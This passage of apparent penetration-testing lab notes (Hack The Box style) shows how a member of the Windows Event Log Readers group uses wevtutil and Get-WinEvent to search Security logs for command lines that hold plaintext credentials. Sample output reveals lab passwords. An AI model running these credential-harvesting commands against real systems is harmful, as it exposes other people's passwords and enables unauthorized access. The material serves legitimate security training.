#### Confirming Group Membership

```bash

C:\htb> net localgroup "Event Log Readers"

Alias name     Event Log Readers
Comment        Members of this group can read event logs from local machine

Members

-------------------------------------------------------------------------------
logger
The command completed successfully.
```

#### Searching Security Logs Using  wevtutil

```bash
PS C:\Users\logger> wevtutil qe Security /rd:true /f:text | Select-String "/user"    
```

```output
   Process Command Line:   cmdkey  /add:WEB01 /user:amanda /pass:Passw0rd!
        Process Command Line:   net  use Z: \\DB01\scripts /user:mary W1ntergreen_gum_
        Process Command Line:   net  use T: \\fs01\backups /user:tim MyStr0ngP@ssword
```


#### Passing Credentials to wevtutil


```bash
wevtutil qe Security /rd:true /f:text /r:share01 /u:julie.clay /p:Welcome1 | findstr "/user"
```


#### Searching Security Logs Using Get-WinEvent

```bash
PS C:\Users\logger> Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
 | Select-Object @{name='CommandLine';expression={ $_.Properties[8].Value }}
```


```output
CommandLine
-----------
"C:\Windows\system32\findstr.exe" /user
cmdkey  /add:WEB01 /user:amanda /pass:Passw0rd!
net  use Z: \\DB01\scripts /user:mary W1nter...
net  use T: \\fs01\backups /user:tim MyStr0n...
```

